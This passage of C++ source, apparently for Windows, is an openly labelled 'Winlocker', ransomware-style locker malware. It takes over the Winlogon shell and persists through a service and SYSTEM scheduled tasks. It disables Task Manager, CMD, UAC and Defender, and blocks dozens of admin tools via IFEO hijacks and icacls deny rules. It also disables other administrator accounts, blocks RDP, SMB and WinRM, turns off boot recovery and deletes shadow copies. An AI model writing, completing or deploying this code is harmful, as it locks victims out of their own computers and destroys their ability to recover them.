// language: C++, file: main.cpp, target: Windows 11, MSVC
// Winlocker with corrected recovery: restores Shell/Userinit/StubPath BEFORE killing explorer,
// kills TIMER_HEAL before recovery, re-enables services, and re-spawns shell once cleanly.
#include <windows.h>
#include <commctrl.h>
#include <shlobj.h>
#include <shellapi.h>
#include <tlhelp32.h>
#include <psapi.h>
#include <wincrypt.h>
#include <wtsapi32.h>
#include <lm.h>
#include <winsvc.h>
#include <string>
#include <vector>
#include <random>
#include <cwchar>
#include <cstdio>
#include <ctime>
#include <cstdarg>
#include <olectl.h>
#include <shlwapi.h>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "gdi32.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "oleaut32.lib")
#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "wtsapi32.lib")
#pragma comment(lib, "comctl32.lib")
#pragma comment(lib, "netapi32.lib")
#pragma comment(lib, "oleacc.lib")
#pragma comment(lib, "shlwapi.lib")

// ============================================================
// CONFIG
// ============================================================
static const wchar_t* UNLOCK_PASSWORD = L"4999283859393";
static const wchar_t* SVC_NAME        = L"WinSvcHost";
static const wchar_t* TASK_ONLOGON    = L"WinSvcHost";
static const wchar_t* TASK_ONSTART    = L"WinSvcHostBoot";
static const wchar_t* REG_ROOT        = L"SOFTWARE\\Microsoft\\VantaWinlocker";
static const wchar_t* REG_BACKUP_SUB  = L"SOFTWARE\\Microsoft\\VantaWinlocker\\backup";
static const int IDR_SKULL            = 101;

static std::wstring g_InstallDir;
static std::wstring g_ExePath;
static bool g_Recovering = false;
static int  g_Attempts = 0;
static std::wstring g_PcId;
static bool g_PasswordError = false;

// ============================================================
// UTIL
// ============================================================
static std::wstring RandomName()
{
    wchar_t buf[16];
    static const wchar_t chars[] = L"abcdefghijklmnopqrstuvwxyz0123456789";
    std::mt19937 rng((unsigned)GetTickCount64() ^ (unsigned)(uintptr_t)&buf);
    for (int i = 0; i < 12; i++) buf[i] = chars[rng() % 36];
    buf[12] = 0;
    return buf;
}

static std::wstring GetProgramDataDir()
{
    wchar_t buf[MAX_PATH];
    if (SUCCEEDED(SHGetFolderPathW(nullptr, CSIDL_COMMON_APPDATA, nullptr, 0, buf)))
        return buf;
    return L"C:\\ProgramData";
}

static void EnsureDir(const std::wstring& path)
{
    std::wstring cur;
    for (wchar_t c : path)
    {
        cur += c;
        if (c == L'\\') CreateDirectoryW(cur.c_str(), nullptr);
    }
    CreateDirectoryW(path.c_str(), nullptr);
}

static std::wstring MakePcId()
{
    wchar_t comp[256]; DWORD csz = 256;
    GetComputerNameW(comp, &csz);
    unsigned h = 2166136261u;
    for (wchar_t* p = comp; *p; ++p) { h ^= (unsigned)*p; h *= 16777619u; }
    wchar_t out[32];
    swprintf(out, 32, L"%08X", h);
    return out;
}

// ============================================================
// REGISTRY
// ============================================================
static bool RegSetStr(HKEY hive, const wchar_t* sub, const wchar_t* name, const std::wstring& value)
{
    HKEY k;
    if (RegCreateKeyExW(hive, sub, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &k, nullptr) != ERROR_SUCCESS)
        return false;
    LSTATUS r = RegSetValueExW(k, name, 0, REG_SZ,
        (const BYTE*)value.c_str(), (DWORD)((value.size() + 1) * sizeof(wchar_t)));
    RegCloseKey(k);
    return r == ERROR_SUCCESS;
}

static bool RegSetDword(HKEY hive, const wchar_t* sub, const wchar_t* name, DWORD value)
{
    HKEY k;
    if (RegCreateKeyExW(hive, sub, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &k, nullptr) != ERROR_SUCCESS)
        return false;
    LSTATUS r = RegSetValueExW(k, name, 0, REG_DWORD, (const BYTE*)&value, sizeof(value));
    RegCloseKey(k);
    return r == ERROR_SUCCESS;
}

static std::wstring RegGetStr(HKEY hive, const wchar_t* sub, const wchar_t* name, const wchar_t* def = L"")
{
    HKEY k;
    if (RegOpenKeyExW(hive, sub, 0, KEY_QUERY_VALUE, &k) != ERROR_SUCCESS) return def;
    wchar_t buf[4096]; DWORD sz = sizeof(buf); DWORD type = 0;
    LSTATUS r = RegQueryValueExW(k, name, nullptr, &type, (BYTE*)buf, &sz);
    RegCloseKey(k);
    if (r != ERROR_SUCCESS || type != REG_SZ) return def;
    return buf;
}

static void RegDeleteValueSafe(HKEY hive, const wchar_t* sub, const wchar_t* name)
{
    HKEY k;
    if (RegOpenKeyExW(hive, sub, 0, KEY_SET_VALUE, &k) == ERROR_SUCCESS)
    {
        RegDeleteValueW(k, name);
        RegCloseKey(k);
    }
}

static void RegDeleteKeyTreeSafe(HKEY hive, const wchar_t* sub)
{
    HKEY k;
    if (RegOpenKeyExW(hive, sub, 0, KEY_ALL_ACCESS, &k) == ERROR_SUCCESS)
    {
        RegDeleteTreeW(k, nullptr);
        RegCloseKey(k);
        RegDeleteKeyW(hive, sub);
    }
}

static void BackupAndSet(HKEY hive, const wchar_t* sub, const wchar_t* name, DWORD value)
{
    std::wstring backupKey = std::wstring(REG_BACKUP_SUB) + L"\\" + sub + L"\\" + name;
    HKEY bk;
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, backupKey.c_str(), 0, nullptr, 0,
        KEY_SET_VALUE | KEY_QUERY_VALUE, nullptr, &bk, nullptr) == ERROR_SUCCESS)
    {
        DWORD saved = 0, savedSize = sizeof(saved), savedType = 0;
        LSTATUS check = RegQueryValueExW(bk, L"__saved__", nullptr, &savedType,
            (BYTE*)&saved, &savedSize);
        if (check != ERROR_SUCCESS)
        {
            HKEY ok;
            if (RegOpenKeyExW(hive, sub, 0, KEY_QUERY_VALUE, &ok) == ERROR_SUCCESS)
            {
                DWORD old = 0, sz = sizeof(old), type = 0;
                if (RegQueryValueExW(ok, name, nullptr, &type, (BYTE*)&old, &sz) == ERROR_SUCCESS)
                    RegSetValueExW(bk, L"value_dword", 0, REG_DWORD, (BYTE*)&old, sizeof(old));
                RegCloseKey(ok);
            }
            DWORD one = 1;
            RegSetValueExW(bk, L"__saved__", 0, REG_DWORD, (BYTE*)&one, sizeof(one));
        }
        RegCloseKey(bk);
    }
    RegSetDword(hive, sub, name, value);
}

static void RestoreDword(HKEY hive, const wchar_t* sub, const wchar_t* name)
{
    std::wstring backupKey = std::wstring(REG_BACKUP_SUB) + L"\\" + sub + L"\\" + name;
    HKEY bk;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, backupKey.c_str(), 0, KEY_QUERY_VALUE, &bk) != ERROR_SUCCESS)
        return;
    DWORD old = 0, sz = sizeof(old), type = 0;
    LSTATUS r = RegQueryValueExW(bk, L"value_dword", nullptr, &type, (BYTE*)&old, &sz);
    RegCloseKey(bk);
    if (r == ERROR_SUCCESS)
        RegSetDword(hive, sub, name, old);
    else
        RegDeleteValueSafe(hive, sub, name);
}

static void BackupAndSetStr(HKEY hive, const wchar_t* sub, const wchar_t* name, const std::wstring& value)
{
    std::wstring backupKey = std::wstring(REG_BACKUP_SUB) + L"\\" + sub + L"\\" + name;
    HKEY bk;
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, backupKey.c_str(), 0, nullptr, 0,
        KEY_SET_VALUE | KEY_QUERY_VALUE, nullptr, &bk, nullptr) == ERROR_SUCCESS)
    {
        DWORD saved = 0, sz = sizeof(saved), type = 0;
        if (RegQueryValueExW(bk, L"__saved__", nullptr, &type, (BYTE*)&saved, &sz) != ERROR_SUCCESS)
        {
            std::wstring old = RegGetStr(hive, sub, name, L"");
            if (!old.empty())
                RegSetValueExW(bk, L"value_str", 0, REG_SZ, (BYTE*)old.c_str(),
                    (DWORD)((old.size() + 1) * sizeof(wchar_t)));
            DWORD one = 1;
            RegSetValueExW(bk, L"__saved__", 0, REG_DWORD, (BYTE*)&one, sizeof(one));
        }
        RegCloseKey(bk);
    }
    RegSetStr(hive, sub, name, value);
}

static void RestoreStr(HKEY hive, const wchar_t* sub, const wchar_t* name)
{
    std::wstring backupKey = std::wstring(REG_BACKUP_SUB) + L"\\" + sub + L"\\" + name;
    HKEY bk;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, backupKey.c_str(), 0, KEY_QUERY_VALUE, &bk) != ERROR_SUCCESS)
        return;
    wchar_t buf[4096]; DWORD sz = sizeof(buf), type = 0;
    LSTATUS r = RegQueryValueExW(bk, L"value_str", nullptr, &type, (BYTE*)buf, &sz);
    RegCloseKey(bk);
    if (r == ERROR_SUCCESS)
        RegSetStr(hive, sub, name, buf);
}

// ============================================================
// PROCESS
// ============================================================
static void KillProcessesByName(const wchar_t* name)
{
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return;
    PROCESSENTRY32W pe = { sizeof(pe) };
    if (Process32FirstW(snap, &pe))
    {
        do {
            if (_wcsicmp(pe.szExeFile, name) == 0)
            {
                HANDLE h = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                if (h)
                {
                    TerminateProcess(h, 1);
                    WaitForSingleObject(h, 2000);
                    CloseHandle(h);
                }
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
}

static DWORD RunHidden(const std::wstring& cmdline)
{
    STARTUPINFOW si = { sizeof(si) };
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi = {};
    std::wstring c = cmdline;
    if (!CreateProcessW(nullptr, c.data(), nullptr, nullptr, FALSE,
        CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi))
        return (DWORD)-1;
    WaitForSingleObject(pi.hProcess, 30000);
    DWORD ec = 0;
    GetExitCodeProcess(pi.hProcess, &ec);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    return ec;
}

// ============================================================
// SCM
// ============================================================
static bool ScCreateService(const std::wstring& exePath)
{
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CREATE_SERVICE);
    if (!scm) return false;

    SC_HANDLE svc = CreateServiceW(
        scm, SVC_NAME, SVC_NAME,
        SERVICE_ALL_ACCESS,
        SERVICE_WIN32_OWN_PROCESS,
        SERVICE_AUTO_START,
        SERVICE_ERROR_IGNORE,
        exePath.c_str(),
        nullptr, nullptr, nullptr, nullptr, nullptr);

    if (!svc)
    {
        DWORD err = GetLastError();
        if (err == ERROR_SERVICE_EXISTS)
            svc = OpenServiceW(scm, SVC_NAME, SERVICE_ALL_ACCESS);
        else
        {
            CloseServiceHandle(scm);
            return false;
        }
    }
    if (!svc) { CloseServiceHandle(scm); return false; }

    SERVICE_FAILURE_ACTIONSW fa = {};
    SC_ACTION actions[3] = {
        { SC_ACTION_RESTART, 1000 },
        { SC_ACTION_RESTART, 1000 },
        { SC_ACTION_RESTART, 1000 }
    };
    fa.dwResetPeriod = 0;
    fa.cActions = 3;
    fa.lpsaActions = actions;
    ChangeServiceConfig2W(svc, SERVICE_CONFIG_FAILURE_ACTIONS, &fa);
    StartServiceW(svc, 0, nullptr);
    CloseServiceHandle(svc);
    CloseServiceHandle(scm);
    return true;
}

static bool ScServiceRunning()
{
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (!scm) return false;
    SC_HANDLE svc = OpenServiceW(scm, SVC_NAME, SERVICE_QUERY_STATUS);
    if (!svc) { CloseServiceHandle(scm); return false; }
    SERVICE_STATUS ss = {};
    BOOL ok = QueryServiceStatus(svc, &ss);
    CloseServiceHandle(svc);
    CloseServiceHandle(scm);
    return ok && ss.dwCurrentState == SERVICE_RUNNING;
}

static void ScStopAndDelete()
{
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (!scm) return;
    SC_HANDLE svc = OpenServiceW(scm, SVC_NAME, SERVICE_STOP | DELETE | SERVICE_QUERY_STATUS);
    if (svc)
    {
        SERVICE_STATUS ss = {};
        ControlService(svc, SERVICE_CONTROL_STOP, &ss);
        DeleteService(svc);
        CloseServiceHandle(svc);
    }
    CloseServiceHandle(scm);
}

// ============================================================
// PERSISTENCE
// ============================================================
static void InstallPersistence()
{
    std::wstring runKey = L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run";
    BackupAndSetStr(HKEY_LOCAL_MACHINE, runKey.c_str(), SVC_NAME, g_ExePath);

    const wchar_t* WINLOGON = L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon";

    std::wstring oldShell = RegGetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Shell", L"explorer.exe");
    std::wstring oldUserinit = RegGetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Userinit", L"C:\\Windows\\system32\\userinit.exe,");

    std::wstring bs = std::wstring(REG_BACKUP_SUB) + L"\\Winlogon_Shell";
    RegSetStr(HKEY_LOCAL_MACHINE, bs.c_str(), L"value", oldShell);
    std::wstring bu = std::wstring(REG_BACKUP_SUB) + L"\\Winlogon_Userinit";
    RegSetStr(HKEY_LOCAL_MACHINE, bu.c_str(), L"value", oldUserinit);

    std::wstring shellCmd = L"\"" + g_ExePath + L"\" --bg";
    RegSetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Shell", shellCmd);
    RegSetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Userinit", L"C:\\Windows\\system32\\userinit.exe,");

    // Do NOT set StubPath — StubPath is AppInit-adjacent and causes logon hangs / black screen
    // if it runs before the shell. We rely on Shell + service + tasks instead.

    ScCreateService(g_ExePath);

    wchar_t cmd[2048];
    swprintf(cmd, 2048, L"schtasks /create /sc onlogon /tn \"%s\" /tr \"%s\" /rl highest /ru \"SYSTEM\" /f", TASK_ONLOGON, g_ExePath.c_str());
    RunHidden(cmd);
    swprintf(cmd, 2048, L"schtasks /create /sc onstart /tn \"%s\" /tr \"%s\" /rl highest /ru \"SYSTEM\" /f", TASK_ONSTART, g_ExePath.c_str());
    RunHidden(cmd);
}

static void EnsurePersistence()
{
    // Only ensure what we still use — never re-write StubPath
    if (!ScServiceRunning())
        ScCreateService(g_ExePath);

    const wchar_t* WINLOGON = L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon";

    std::wstring shellCmd = L"\"" + g_ExePath + L"\" --bg";
    std::wstring shell = RegGetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Shell", L"");
    if (_wcsicmp(shell.c_str(), shellCmd.c_str()) != 0)
        RegSetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Shell", shellCmd);

    wchar_t cmd[1024];
    swprintf(cmd, 1024, L"schtasks /query /tn \"%s\"", TASK_ONLOGON);
    if (RunHidden(cmd) != 0)
    {
        swprintf(cmd, 1024, L"schtasks /create /sc onlogon /tn \"%s\" /tr \"%s\" /rl highest /ru \"SYSTEM\" /f", TASK_ONLOGON, g_ExePath.c_str());
        RunHidden(cmd);
    }
    swprintf(cmd, 1024, L"schtasks /query /tn \"%s\"", TASK_ONSTART);
    if (RunHidden(cmd) != 0)
    {
        swprintf(cmd, 1024, L"schtasks /create /sc onstart /tn \"%s\" /tr \"%s\" /rl highest /ru \"SYSTEM\" /f", TASK_ONSTART, g_ExePath.c_str());
        RunHidden(cmd);
    }
}

// ============================================================
// WINLOGON RESTORE — fixes black screen: restore BEFORE killing explorer
// ============================================================
static void RestoreWinlogon()
{
    const wchar_t* WINLOGON = L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon";

    // Shell
    std::wstring bs = std::wstring(REG_BACKUP_SUB) + L"\\Winlogon_Shell";
    std::wstring oldShell = RegGetStr(HKEY_LOCAL_MACHINE, bs.c_str(), L"value", L"explorer.exe");
    RegSetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Shell", oldShell);

    // Userinit
    std::wstring bu = std::wstring(REG_BACKUP_SUB) + L"\\Winlogon_Userinit";
    std::wstring oldUi = RegGetStr(HKEY_LOCAL_MACHINE, bu.c_str(), L"value", L"C:\\Windows\\system32\\userinit.exe,");
    RegSetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Userinit", oldUi);

    // StubPath — always delete on restore (we no longer set it, but clean up legacy locks)
    RegDeleteValueSafe(HKEY_LOCAL_MACHINE, WINLOGON, L"StubPath");
    RestoreStr(HKEY_LOCAL_MACHINE, WINLOGON, L"StubPath");
    RegDeleteValueSafe(HKEY_LOCAL_MACHINE, WINLOGON, L"StubPath");
}

// ============================================================
// POLICIES / IFEO / ACL / HARDENING
// ============================================================
struct PolicyEntry { const wchar_t* key; const wchar_t* val; DWORD value; };
static const PolicyEntry g_Policies[] = {
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableTaskMgr", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableRegistryTools", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableCMD", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"NoLogoff", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableLockWorkstation", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"EnableLUA", 0 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"FilterAdministratorToken", 0 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableChangePassword", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableSwitchUserOption", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"HideFastUserSwitching", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableCAD", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"NoDispAppearancePage", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"NoDispBackgroundPage", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"NoDispScrSavPage", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"NoDispSettingsPage", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoRun", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoViewContextMenu", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoTrayContextMenu", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoWinKeys", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoFileMenu", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoClose", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoDesktop", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"HideClock", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoControlPanel", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoSetFolders", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoSetTaskbar", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoFind", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoStartMenuSubFolders", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"StartMenuLogOff", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoChangeStartMenu", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoViewOnDrive", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoFolderOptions", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoManageMyComputerVerb", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\WindowsUpdate\\AU", L"NoAutoUpdate", 1 },
    { L"SOFTWARE\\Policies\\Microsoft\\Windows Defender", L"DisableAntiSpyware", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"EnableSecureUIAPaths", 0 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"ConsentPromptBehaviorAdmin", 0 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"PromptOnSecureDesktop", 0 },
};

static void ApplyPolicies()
{
    for (auto& p : g_Policies)
        BackupAndSet(HKEY_LOCAL_MACHINE, p.key, p.val, p.value);
}

static void RestorePolicies()
{
    for (auto& p : g_Policies)
        RestoreDword(HKEY_LOCAL_MACHINE, p.key, p.val);
    RegDeleteKeyTreeSafe(HKEY_LOCAL_MACHINE, REG_BACKUP_SUB);
}

static const wchar_t* g_IfeoTargets[] = {
    L"regedit.exe", L"regedt32.exe", L"cmd.exe", L"powershell.exe", L"pwsh.exe",
    L"taskmgr.exe", L"msconfig.exe", L"mmc.exe", L"gpedit.msc", L"secpol.msc",
    L"eventvwr.exe", L"services.msc", L"devmgmt.msc", L"diskmgmt.msc",
    L"compmgmt.msc", L"lusrmgr.msc", L"control.exe", L"taskkill.exe",
    L"shutdown.exe", L"wscript.exe", L"cscript.exe", L"mshta.exe", L"reg.exe",
    L"net.exe", L"net1.exe", L"sc.exe", L"schtasks.exe", L"powershell_ise.exe",
    L"wt.exe", L"bash.exe", L"wsl.exe", L"notepad.exe",
    L"procexp.exe", L"procexp64.exe", L"procmon.exe", L"procmon64.exe",
    L"resmon.exe", L"perfmon.exe", L"msinfo32.exe", L"dxdiag.exe", L"systeminfo.exe",
    L"wbemtest.exe", L"wmic.exe", L"rundll32.exe", L"regsvr32.exe",
    L"eventvwr.msc", L"fsmgmt.msc", L"dfrgui.exe", L"cleanmgr.exe", L"tasklist.exe"
};

static void ApplyIfeo()
{
    std::wstring dbg = L"C:\\Windows\\System32\\rundll32.exe";
    for (auto t : g_IfeoTargets)
    {
        std::wstring k = std::wstring(L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\") + t;
        BackupAndSetStr(HKEY_LOCAL_MACHINE, k.c_str(), L"Debugger", dbg);
    }
}

static void RestoreIfeo()
{
    for (auto t : g_IfeoTargets)
    {
        std::wstring k = std::wstring(L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\") + t;
        RestoreStr(HKEY_LOCAL_MACHINE, k.c_str(), L"Debugger");
        RegDeleteValueSafe(HKEY_LOCAL_MACHINE, k.c_str(), L"Debugger");
    }
}

static const wchar_t* g_AclTargets[] = {
    L"C:\\Windows\\System32\\regedit.exe", L"C:\\Windows\\System32\\taskmgr.exe",
    L"C:\\Windows\\System32\\cmd.exe", L"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    L"C:\\Windows\\System32\\msconfig.exe", L"C:\\Windows\\System32\\mmc.exe",
    L"C:\\Windows\\System32\\lusrmgr.msc", L"C:\\Windows\\System32\\compmgmt.msc",
    L"C:\\Windows\\System32\\net.exe", L"C:\\Windows\\System32\\net1.exe",
    L"C:\\Windows\\System32\\sc.exe",
    L"C:\\Windows\\System32\\resmon.exe", L"C:\\Windows\\System32\\perfmon.exe",
    L"C:\\Windows\\System32\\msinfo32.exe", L"C:\\Windows\\System32\\dxdiag.exe",
    L"C:\\Windows\\System32\\wmic.exe", L"C:\\Windows\\System32\\pwsh.exe",
    L"C:\\Windows\\System32\\regedt32.exe", L"C:\\Windows\\System32\\mshta.exe",
    L"C:\\Windows\\System32\\cscript.exe", L"C:\\Windows\\System32\\wscript.exe",
    L"C:\\Windows\\System32\\rundll32.exe", L"C:\\Windows\\System32\\regsvr32.exe",
    L"C:\\Windows\\System32\\gpedit.msc", L"C:\\Windows\\System32\\secpol.msc",
    L"C:\\Windows\\System32\\services.msc", L"C:\\Windows\\System32\\eventvwr.msc",
    L"C:\\Windows\\System32\\diskmgmt.msc", L"C:\\Windows\\System32\\devmgmt.msc",
    L"C:\\Windows\\System32\\compmgmt.msc", L"C:\\Windows\\System32\\tasklist.exe"
};

static void ApplyAcl()
{
    for (auto p : g_AclTargets)
    {
        DWORD attr = GetFileAttributesW(p);
        if (attr == INVALID_FILE_ATTRIBUTES) continue;
        std::wstring cmd = std::wstring(L"icacls \"") + p + L"\" /deny \"Users:(X)\" /deny \"Everyone:(X)\"";
        RunHidden(cmd);
    }
}

static void RestoreAcl()
{
    for (auto p : g_AclTargets)
    {
        DWORD attr = GetFileAttributesW(p);
        if (attr == INVALID_FILE_ATTRIBUTES) continue;
        std::wstring cmd = std::wstring(L"icacls \"") + p + L"\" /remove:d \"Users\" /remove:d \"Everyone\"";
        RunHidden(cmd);
    }
}

static void ApplyNetworkBlock()
{
    RegSetDword(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\Terminal Server", L"fDenyTSConnections", 1);
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (scm)
    {
        const wchar_t* svcs[] = { L"TermService", L"WinRM", L"LanmanServer", L"RemoteRegistry" };
        for (auto name : svcs)
        {
            SC_HANDLE svc = OpenServiceW(scm, name, SERVICE_STOP | SERVICE_CHANGE_CONFIG | SERVICE_QUERY_STATUS);
            if (svc)
            {
                SERVICE_STATUS ss = {};
                ControlService(svc, SERVICE_CONTROL_STOP, &ss);
                ChangeServiceConfigW(svc, SERVICE_NO_CHANGE, SERVICE_DISABLED, SERVICE_NO_CHANGE, nullptr, nullptr, nullptr, nullptr, nullptr, nullptr, nullptr);
                CloseServiceHandle(svc);
            }
        }
        CloseServiceHandle(scm);
    }
    RunHidden(L"netsh advfirewall firewall add rule name=\"BlockSMB\" dir=in action=block protocol=TCP localport=445");
    RunHidden(L"netsh advfirewall firewall add rule name=\"BlockWinRM\" dir=in action=block protocol=TCP localport=5985,5986");
}

static void RestoreNetworkBlock()
{
    // Restore fDenyTSConnections first
    RegSetDword(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\Terminal Server", L"fDenyTSConnections", 0);

    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (scm)
    {
        struct SvcRestore { const wchar_t* name; DWORD start; };
        const SvcRestore svcs[] = {
            { L"TermService", SERVICE_DEMAND_START },
            { L"WinRM", SERVICE_DEMAND_START },
            { L"LanmanServer", SERVICE_AUTO_START },
            { L"RemoteRegistry", SERVICE_DISABLED }
        };
        for (auto& s : svcs)
        {
            SC_HANDLE svc = OpenServiceW(scm, s.name, SERVICE_CHANGE_CONFIG | SERVICE_START);
            if (svc)
            {
                ChangeServiceConfigW(svc, SERVICE_NO_CHANGE, s.start, SERVICE_NO_CHANGE, nullptr, nullptr, nullptr, nullptr, nullptr, nullptr, nullptr);
                if (s.start == SERVICE_AUTO_START)
                    StartServiceW(svc, 0, nullptr);
                CloseServiceHandle(svc);
            }
        }
        CloseServiceHandle(scm);
    }
    RunHidden(L"netsh advfirewall firewall delete rule name=\"BlockSMB\"");
    RunHidden(L"netsh advfirewall firewall delete rule name=\"BlockWinRM\"");
}

static void DisableOtherAdmins()
{
    LOCALGROUP_MEMBERS_INFO_3* members = nullptr;
    DWORD read = 0, total = 0;
    NET_API_STATUS st = NetLocalGroupGetMembers(nullptr, L"Administrators", 3, (LPBYTE*)&members, MAX_PREFERRED_LENGTH, &read, &total, nullptr);
    if (st != NERR_Success) return;

    std::wstring current;
    wchar_t ubuf[256]; DWORD usz = 256;
    if (GetUserNameW(ubuf, &usz)) current = ubuf;

    for (DWORD i = 0; i < read; i++)
    {
        std::wstring name = members[i].lgrmi3_domainandname;
        size_t pos = name.find(L'\\');
        if (pos != std::wstring::npos) name = name.substr(pos + 1);
        if (_wcsicmp(name.c_str(), current.c_str()) == 0) continue;
        if (_wcsicmp(name.c_str(), L"Administrator") == 0) continue;
        USER_INFO_1008 info = {};
        info.usri1008_flags = UF_SCRIPT;
        NetUserSetInfo(nullptr, name.c_str(), 1008, (LPBYTE)&info, nullptr);
    }
    NetApiBufferFree(members);
}

static void ApplyHardening()
{
    RunHidden(L"bcdedit /set {current} recoveryenabled No");
    RunHidden(L"bcdedit /set {current} bootstatuspolicy IgnoreAllFailures");
    RunHidden(L"bcdedit /set {current} bootmenupolicy Standard");
    RunHidden(L"bcdedit /timeout 0");
    RunHidden(L"bcdedit /deletevalue {current} safeboot");
    RunHidden(L"reagentc /disable");
    RunHidden(L"powercfg /h off");
    RegSetDword(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\Session Manager\\Power", L"HiberbootEnabled", 0);
    RunHidden(L"vssadmin delete shadows /all /quiet");
}

static void RestoreHardening()
{
    RunHidden(L"bcdedit /set {current} recoveryenabled Yes");
    RunHidden(L"bcdedit /set {current} bootmenupolicy Standard");
    RunHidden(L"reagentc /enable");
    RunHidden(L"powercfg /h on");
    RegSetDword(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\Session Manager\\Power", L"HiberbootEnabled", 1);
}

// ============================================================
